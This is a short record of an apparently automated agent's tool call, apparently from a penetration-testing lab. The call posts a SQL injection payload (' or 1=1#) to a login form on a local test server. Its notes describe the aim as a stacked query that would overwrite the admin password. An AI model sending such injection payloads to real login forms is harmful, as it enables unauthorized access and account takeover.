# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, Success means stacked query worked and password changed to test123; username means SQL error (multi-query not supported); password means row returned but hash mismatch","directly_call_identifier":"test_stacked_query_multi","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"response","method":"POST","post-params":"username=admin\u0026password=' or 1=1#\u0026submit=submit","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32812/index.php"}}
```

